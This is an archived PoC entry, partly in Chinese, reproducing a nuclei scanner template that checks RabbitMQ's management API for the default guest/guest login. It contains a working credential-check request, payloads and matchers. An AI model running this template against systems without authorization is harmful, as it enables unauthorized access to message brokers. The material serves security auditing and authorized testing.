---
title: 'rabbitmq-default-login: RabbitMQ Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: RabbitMQ
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/rabbitmq/rabbitmq-default-login.yaml
biupoc_url: https://poc.biu.life/ti/C0bDREvGaHsWCBZHNTE-urFnXqEyzhkKiVXOBId1oI_t9wwmvGKrO-wFJZLu2MGQqBFQ7HYGDzc4GXKB
references:
- https://rabbitgui.com/blog/rabbitmq-default-login
- https://www.rabbitmq.com/docs/access-control
- https://stackoverflow.com/questions/45660189/password-of-rabbitmq-system-user
- https://www.rabbitmq.com/docs/passwords
- https://github.com/rabbitmq/default-user-credential-updater
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/rabbitmq/rabbitmq-default-login.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/rabbitmq_default_login/
- https://s4e.io/tools/rabbitmq-amqp-default-login-scanner
- https://www.rabbitmq.com/docs/management
- https://serverfault.com/questions/980197/set-rabbitmq-default-guest-password-to-something-else
---

# rabbitmq-default-login: RabbitMQ Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/C0bDREvGaHsWCBZHNTE-urFnXqEyzhkKiVXOBId1oI_t9wwmvGKrO-wFJZLu2MGQqBFQ7HYGDzc4GXKB) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：RabbitMQ
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

RabbitMQ default admin credentials were discovered.

## PoC

```yaml
id: rabbitmq-default-login

info:
  name: RabbitMQ Default Login
  author: fyoorer,dwisiswant0
  severity: high
  description: RabbitMQ default admin credentials were discovered.
  reference:
    - https://onlinehelp.coveo.com/en/ces/7.0/administrator/changing_the_rabbitmq_administrator_password.htm
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: rabbitmq,default-login,vuln

http:
  - raw:
      - |
        GET /api/whoami HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Authorization: Basic {{base64(username + ':' + password)}}

    payloads:
      username:
        - guest
      password:
        - guest
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "application/json"
        part: header

      - type: word
        words:
          - "{\"name\":\"guest\""
        part: body

      - type: status
        status:
          - 200
# digest: 4b0a004830460221009d9a82e346f8853c0638c89b76f9ab5337e8ecd5c6257165c7a2cae5b8b8efef0221008684914024f116ec639b2cce236e2a6409fb0b53cb647b2d446b68feb9b9b78c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_rabbitmq-default-login-rabbitmq-default-login.yaml`](../../pocs/2025/2025_rabbitmq-default-login-rabbitmq-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/rabbitmq/rabbitmq-default-login.yaml
- https://rabbitgui.com/blog/rabbitmq-default-login
- https://www.rabbitmq.com/docs/access-control
- https://stackoverflow.com/questions/45660189/password-of-rabbitmq-system-user
- https://www.rabbitmq.com/docs/passwords
- https://github.com/rabbitmq/default-user-credential-updater
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/rabbitmq/rabbitmq-default-login.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/rabbitmq_default_login/
- https://s4e.io/tools/rabbitmq-amqp-default-login-scanner
- https://www.rabbitmq.com/docs/management
- https://serverfault.com/questions/980197/set-rabbitmq-default-guest-password-to-something-else
